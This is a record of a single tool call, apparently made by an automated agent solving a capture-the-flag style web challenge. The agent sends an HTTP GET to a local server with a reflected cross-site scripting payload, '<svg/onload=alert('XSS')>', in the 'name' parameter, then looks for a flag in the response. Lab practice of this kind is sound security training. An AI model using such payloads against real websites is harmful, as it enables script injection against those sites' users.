# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check full response for flag or payload rendering context","directly_call_identifier":"page_name_full_response_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"name=\u003csvg/onload=alert('XSS')\u003e","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32806/page"},"next_movements":[{"id":"extract_flag_from_response","op":"doing"}]}
```

